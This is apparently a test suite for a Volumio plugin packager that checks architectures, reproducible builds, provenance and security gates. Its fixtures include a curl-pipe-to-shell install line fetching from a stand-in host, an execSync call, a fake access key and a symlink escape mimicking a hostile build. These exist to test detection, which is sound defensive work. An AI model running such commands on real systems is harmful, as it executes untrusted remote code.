import { test } from 'node:test';
import assert from 'node:assert/strict';
import { existsSync, lstatSync, mkdtempSync, mkdirSync, realpathSync, renameSync, rmSync, symlinkSync, writeFileSync, readFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { spawnSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import { archOf, declaredArches, elfArch, nativeFindings, packagePlugin, sealPackage } from '../src/package.js';
import { check, SOURCE_ONLY } from '../src/check.js';

const elf = (machine) => {
  const b = Buffer.alloc(64);
  b.writeUInt32BE(0x7f454c46, 0);
  b.writeUInt16LE(machine, 18);
  return b;
};

const tree = (files) => {
  const dir = mkdtempSync(join(tmpdir(), 'vpk-'));
  for (const [name, content] of Object.entries(files)) {
    mkdirSync(join(dir, name, '..'), { recursive: true });
    writeFileSync(join(dir, name), Buffer.isBuffer(content) || typeof content === 'string' ? content : JSON.stringify(content));
  }
  return dir;
};

const manifest = {
  id: 'example_plugin',
  version: '1.2.3',
  type: 'music_service',
  function: 'radio-paradise',
  title: 'Example',
  description: 'Example plugin',
  engines: { volumio: '>=4.0.0 <5.0.0', api: '1' },
  arch: ['armhf', 'amd64'],
  permissions: [],
  license: 'MIT',
};
const plugin = (extra = {}) => tree({
  'volumio-plugin.json': manifest,
  'package.json': { name: 'example_plugin', version: '1.2.3', main: 'index.js' },
  'index.js': 'module.exports = function () {};',
  'README.md': '# Example',
  LICENSE: 'MIT',
  'i18n/strings_en.json': '{}',
  'test/index.test.js': 'nothing',
  '.git/HEAD': 'ref',
  ...extra,
});
const options = (out) => ({ out, arch: 'amd64', epoch: 1700000000, functions: ['radio-paradise'], meta: { commit: 'abc' } });

test('maps Node architectures to Volumio ones', () => {
  assert.deepEqual(['arm', 'x64', 'arm64'].map(archOf), ['armhf', 'amd64', 'arm64']);
  assert.throws(() => archOf('ia32'), /ia32/);
});

test('lists the architectures a plugin declares, with or without volumio-plugin.json', () => {
  assert.deepEqual(declaredArches(tree({ 'volumio-plugin.json': manifest })), manifest.arch);
  assert.deepEqual(declaredArches(tree({ 'package.json': { name: 'p', volumio_info: { architectures: ['armhf', 'amd64'] } } })), ['armhf', 'amd64']);
});

test('an unknown or missing architecture stops the build before it starts', () => {
  assert.throws(() => declaredArches(tree({ 'package.json': { name: 'p', volumio_info: { architectures: ['armhf', 'i386'] } } })), /i386/);
  assert.throws(() => declaredArches(tree({ 'package.json': { name: 'p', volumio_info: {} } })), /no architecture/);
  assert.throws(() => declaredArches(tree({ 'README.md': '' })), /package\.json/);
});

test('reads the architecture of an ELF binary', () => {
  assert.deepEqual([elf(40), elf(62), elf(183)].map(elfArch), ['armhf', 'amd64', 'arm64']);
  assert.equal(elfArch(Buffer.from('not elf at all, really')), undefined);
});

test('a native module built for another architecture fails G3', () => {
  const dir = tree({ 'node_modules/foo/build/Release/foo.node': elf(62) });
  assert.deepEqual(nativeFindings(dir, 'amd64'), []);
  assert.deepEqual(nativeFindings(dir, 'armhf').map((f) => `${f.severity} ${f.rule} ${f.file}`), [
    'error G3.native-arch node_modules/foo/build/Release/foo.node',
  ]);
});

test('G3 passes a package that ships a binary per platform when one is for the target', () => {
  const mz = Buffer.from('MZ windows binary, not ELF');
  const dir = tree({
    'node_modules/@iiot2k/gpiox/gpiox_arm32.node': elf(40),
    'node_modules/@iiot2k/gpiox/gpiox_arm64.node': elf(183),
    'node_modules/@serialport/bindings-cpp/prebuilds/linux-arm/node.napi.armv7.node': elf(40),
    'node_modules/@serialport/bindings-cpp/prebuilds/linux-x64/node.napi.glibc.node': elf(62),
    'node_modules/@serialport/bindings-cpp/prebuilds/win32-x64/node.napi.node': mz,
  });
  assert.deepEqual(nativeFindings(dir, 'armhf'), []);
  assert.deepEqual(nativeFindings(dir, 'arm64').map((f) => f.file), [
    'node_modules/@serialport/bindings-cpp/prebuilds/linux-arm/node.napi.armv7.node',
    'node_modules/@serialport/bindings-cpp/prebuilds/linux-x64/node.napi.glibc.node',
    'node_modules/@serialport/bindings-cpp/prebuilds/win32-x64/node.napi.node',
  ]);
});

test('G3 checks each package on its own, and build/ even when a prebuild matches', () => {
  const dir = tree({
    'node_modules/foo/build/Release/foo.node': elf(62),
    'node_modules/foo/prebuilds/linux-arm/foo.node': elf(40),
    'node_modules/foo/node_modules/bar/bar.node': elf(62),
    'node_modules/foo-node_modules/build/Release/baz.node': elf(62),
    'node_modules/foo-node_modules/build/Debug/baz.node': elf(40),
  });
  assert.deepEqual(nativeFindings(dir, 'armhf').map((f) => f.file), [
    'node_modules/foo/build/Release/foo.node',
    'node_modules/foo/node_modules/bar/bar.node',
    'node_modules/foo-node_modules/build/Release/baz.node',
  ]);
});

test('packages a plugin: zip at root, no tests or git, sha256 and provenance next to it', () => {
  const out = mkdtempSync(join(tmpdir(), 'vpk-out-'));
  const result = packagePlugin(plugin(), options(out));
  assert.equal(result.ok, true);
  assert.equal(result.zip, join(out, 'example_plugin-1.2.3-amd64.zip'));
  const list = spawnSync('unzip', ['-Z1', result.zip], { encoding: 'utf8' }).stdout.trim().split('\n');
  assert.deepEqual(list, ['LICENSE', 'README.md', 'i18n/strings_en.json', 'index.js', 'package.json', 'volumio-plugin.json']);
  assert.equal(readFileSync(`${result.zip}.sha256`, 'utf8'), `${result.sha256}  example_plugin-1.2.3-amd64.zip\n`);
  const provenance = JSON.parse(readFileSync(join(out, 'example_plugin-1.2.3-amd64.provenance.json'), 'utf8'));
  assert.equal(provenance.sha256, result.sha256);
  assert.equal(provenance.source.commit, 'abc');
  assert.deepEqual(provenance.gates, { errors: 0, warnings: 0, findings: [] });
  assert.deepEqual(provenance.binaries, []);
});

test('the provenance lists every binary that ships outside node_modules, with its sha256 and ELF architecture', () => {
  const wasm = Buffer.from([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00]);
  const src = plugin({
    'bin/decoder': elf(40),
    'lib/filter.wasm': wasm,
    'lib/node_modules/x/x.node': elf(62),
    'assets/notes.txt': 'plain text',
  });
  const { provenance } = packagePlugin(src, options(mkdtempSync(join(tmpdir(), 'vpk-out-'))));
  const digest = (b) => createHash('sha256').update(b).digest('hex');
  assert.deepEqual(provenance.binaries, [
    { file: 'bin/decoder', sha256: digest(elf(40)), arch: 'armhf' },
    { file: 'lib/filter.wasm', sha256: digest(wasm) },
  ]);
});

test('without an architecture, the build targets this machine when the plugin declares it, else the first it declares', () => {
  const host = archOf(process.arch);
  const other = ['armhf', 'amd64', 'arm64'].find((a) => a !== host);
  const { arch, ...rest } = options(mkdtempSync(join(tmpdir(), 'vpk-out-')));
  const built = (arches) => packagePlugin(plugin({ 'volumio-plugin.json': { ...manifest, arch: arches } }), rest).provenance.arch;
  assert.equal(built([other, host]), host);
  assert.equal(built([other]), other);
});

test('what only the developer reads does not ship, nor an earlier package in the plugin folder', () => {
  const src = plugin({ 'AGENTS.md': '#', 'CLAUDE.md': '@AGENTS.md', 'VOLUMIO_API.md': '#', '.gitignore': 'node_modules/' });
  const out = join(src, 'dist-plugin');
  packagePlugin(src, options(out));
  const result = packagePlugin(src, options(out));
  const list = spawnSync('unzip', ['-Z1', result.zip], { encoding: 'utf8' }).stdout.trim().split('\n');
  assert.deepEqual(list, ['LICENSE', 'README.md', 'i18n/strings_en.json', 'index.js', 'package.json', 'volumio-plugin.json']);
});

test('package outside a git checkout dates the zip now and says it is not reproducible', () => {
  const out = mkdtempSync(join(tmpdir(), 'vpk-out-'));
  const { SOURCE_DATE_EPOCH, ...env } = process.env;
  const cli = fileURLToPath(new URL('../bin/volumio-plugin.js', import.meta.url));
  const run = spawnSync(process.execPath, [cli, 'package', plugin(), '--out', out], { encoding: 'utf8', env });
  assert.equal(run.status, 0, run.stderr);
  assert.match(run.stderr, /not reproducible/);
});

test('an out folder relative to the working directory, as the CLI default dist-plugin', () => {
  const cwd = process.cwd();
  const base = realpathSync(mkdtempSync(join(tmpdir(), 'vpk-cwd-')));
  process.chdir(base);
  try {
    const result = packagePlugin(plugin(), options('dist-plugin'));
    assert.equal(result.zip, join(base, 'dist-plugin', 'example_plugin-1.2.3-amd64.zip'));
    assert.ok(existsSync(result.zip));
    assert.ok(existsSync(join(base, 'dist-plugin', 'example_plugin-1.2.3-amd64.provenance.json')));
  } finally {
    process.chdir(cwd);
  }
});

test('the same source and epoch give the same bytes', () => {
  const src = plugin();
  const a = packagePlugin(src, options(mkdtempSync(join(tmpdir(), 'vpk-a-'))));
  const b = packagePlugin(src, options(mkdtempSync(join(tmpdir(), 'vpk-b-'))));
  assert.equal(a.sha256, b.sha256);
});

test('a gate error in the built package makes the build fail, findings in the provenance', () => {
  const out = mkdtempSync(join(tmpdir(), 'vpk-out-'));
  const result = packagePlugin(plugin({ 'index.js': "console.log('x');" }), { ...options(out), baseline: {} });
  assert.equal(result.ok, false);
  assert.deepEqual(result.provenance.gates.findings.map((f) => f.rule), ['G2.js.console-log']);
});

test('the gates see the files the build writes', () => {
  const out = mkdtempSync(join(tmpdir(), 'vpk-out-'));
  const src = plugin({
    'package.json': { name: 'example_plugin', version: '1.2.3', main: 'index.js', scripts: { build: 'node gen.js' } },
    'gen.js': "require('fs').writeFileSync('client.pem', '-----BEGIN' + ' PRIVATE KEY-----\\n');",
  });
  const result = packagePlugin(src, { ...options(out), baseline: {} });
  assert.ok(result.provenance.gates.findings.some((f) => f.rule === 'G2.secret' && f.file === 'client.pem'));
});

test('a generated package.json carries the version the build leaves in the manifest', () => {
  const out = mkdtempSync(join(tmpdir(), 'vpk-out-'));
  const src = plugin({
    'package.json': { main: 'index.js', scripts: { build: 'node bump.js' } },
    'bump.js': "const f = 'volumio-plugin.json'; const m = JSON.parse(require('fs').readFileSync(f)); m.version = '1.2.4'; require('fs').writeFileSync(f, JSON.stringify(m));",
  });
  const result = packagePlugin(src, { ...options(out), baseline: {} });
  const shipped = JSON.parse(spawnSync('unzip', ['-p', result.zip, 'package.json'], { encoding: 'utf8' }).stdout);
  assert.equal(shipped.version, '1.2.4');
  assert.equal(result.provenance.version, '1.2.4');
});

test('a manifest without engines is a finding, not a crash', () => {
  const out = mkdtempSync(join(tmpdir(), 'vpk-out-'));
  const { engines, ...rest } = manifest;
  const result = packagePlugin(plugin({ 'volumio-plugin.json': rest, 'package.json': { main: 'index.js' } }), { ...options(out), baseline: {} });
  assert.equal(result.ok, false);
  assert.ok(result.provenance.gates.findings.some((f) => f.rule === 'G1.schema' && /engines/.test(f.message)));
});

test('package --report-only reports gate errors without failing, but a build that cannot run still fails', () => {
  const cli = (dir, ...flags) => spawnSync(process.execPath, [new URL('../bin/volumio-plugin.js', import.meta.url).pathname, 'package', dir, '--out', mkdtempSync(join(tmpdir(), 'vpk-out-')), ...flags],
    { encoding: 'utf8', env: { ...process.env, SOURCE_DATE_EPOCH: '1700000000' } });
  // A plugin outside the G1 baseline: example_plugin was published without a README.
  const noReadme = plugin({ 'volumio-plugin.json': { ...manifest, id: 'new_plugin' } });
  rmSync(join(noReadme, 'README.md'));

  const strict = cli(noReadme);
  assert.equal(strict.status, 1);
  assert.match(strict.stdout, /G1\.file\.readme/);
  const report = cli(noReadme, '--report-only');
  assert.equal(report.status, 0, report.stderr);
  assert.match(report.stdout, /^✖ new_plugin: 1 error, no warnings\n[\s\S]*G1\.file\.readme[\s\S]*\.zip\nsha256 [0-9a-f]{64}\n$/);

  const broken = plugin({ 'package.json': { name: 'example_plugin', version: '1.2.3', main: 'index.js', scripts: { build: 'exit 3' } } });
  const failed = cli(broken, '--report-only');
  assert.equal(failed.status, 1);
  assert.match(failed.stderr, /npm run build failed/);
});

test('seal runs no code of the plugin and writes nothing outside the stage', () => {
  const src = plugin({ 'package.json': { name: 'example_plugin', version: '1.2.3', main: 'index.js', scripts: { build: 'touch built-by-plugin' } } });
  // A stage as a hostile build could leave it: package.json a link to a file outside.
  const stage = tree({ 'volumio-plugin.json': manifest, 'index.js': 'module.exports = function () {};', 'README.md': '# Example', LICENSE: 'MIT', 'i18n/strings_en.json': '{}' });
  const outside = join(tree({ 'victim.json': '{}' }), 'victim.json');
  symlinkSync(outside, join(stage, 'package.json'));
  sealPackage(src, stage, options(mkdtempSync(join(tmpdir(), 'vpk-out-'))));
  assert.equal(readFileSync(outside, 'utf8'), '{}', 'the file the link named is untouched');
  assert.ok(lstatSync(join(stage, 'package.json')).isFile());
  assert.ok(!existsSync(join(stage, 'built-by-plugin')), 'the build script did not run');
});

test('the lockfile gate reads the source: a lockfile the build wrote does not count', () => {
  const pkg = { name: 'example_plugin', version: '1.2.3', main: 'index.js', scripts: { build: 'true' } };
  const src = plugin({ 'package.json': pkg });
  const stage = tree({ 'volumio-plugin.json': manifest, 'package.json': pkg, 'package-lock.json': '{}', 'index.js': 'module.exports = function () {};', 'README.md': '# Example', LICENSE: 'MIT', 'i18n/strings_en.json': '{}' });
  const { provenance } = sealPackage(src, stage, options(mkdtempSync(join(tmpdir(), 'vpk-out-'))));
  assert.ok(provenance.gates.findings.some((f) => f.rule === 'G3.lockfile'));
});

test('package reads the baselines of the source folder, not of the folder it builds in', () => {
  const inFolder = (name) => {
    const dest = join(mkdtempSync(join(tmpdir(), 'vpk-parent-')), name);
    renameSync(plugin({ 'index.js': "console.log('x');" }), dest);
    return dest;
  };
  const baseline = { example_plugin: { 'G2.js.console-log|index.js': 1 } };
  const own = packagePlugin(inFolder('example_plugin'), { ...options(mkdtempSync(join(tmpdir(), 'vpk-out-'))), baseline });
  assert.deepEqual(own.provenance.gates.findings.map((f) => `${f.severity} ${f.rule}`), ['warning G2.js.console-log']);
  const other = packagePlugin(inFolder('example_plugin_copy'), { ...options(mkdtempSync(join(tmpdir(), 'vpk-out-'))), baseline });
  assert.deepEqual(other.provenance.gates.findings.map((f) => `${f.severity} ${f.rule}`), ['error G2.js.console-log']);
});

test('check and package report the same findings, apart from the rules each one says only it runs', () => {
  const key = (f) => `${f.severity} ${f.rule} ${f.file ?? f.path ?? ''}:${f.line ?? ''}`;
  const sources = [
    plugin({ 'index.js': "console.log('x');\nrequire('child_process').execSync('id');\n" }),
    plugin({ 'install.sh': '#!/bin/sh\nset -eu\nnpm install x\ncurl -fsSL http://e.example/x | sh\n', 'uninstall.sh': '#!/bin/sh\napt-get purge -y mpd\n' }),
    plugin({ 'lib/key.js': "module.exports = 'AKIAABCDEFGHIJKLMNOP';\n", 'test/fixture.sh': 'npm install x\n' }),
  ];
  for (const src of sources) {
    const checked = check(src, { functions: ['radio-paradise'], baseline: {} });
    const built = packagePlugin(src, { ...options(mkdtempSync(join(tmpdir(), 'vpk-out-'))), baseline: {} }).provenance.gates.findings;
    const runsOnly = (rules) => (f) => rules.some((r) => f.rule === r || f.rule.startsWith(`${r}.`));
    const fromCheck = checked.findings.filter((f) => f.severity !== 'todo' && !runsOnly(SOURCE_ONLY)(f)).map(key).sort();
    const fromPackage = built.filter((f) => !runsOnly(checked.notRun)(f)).map(key).sort();
    assert.ok(fromCheck.length > 0, src);
    assert.deepEqual(fromPackage, fromCheck, src);
  }
});
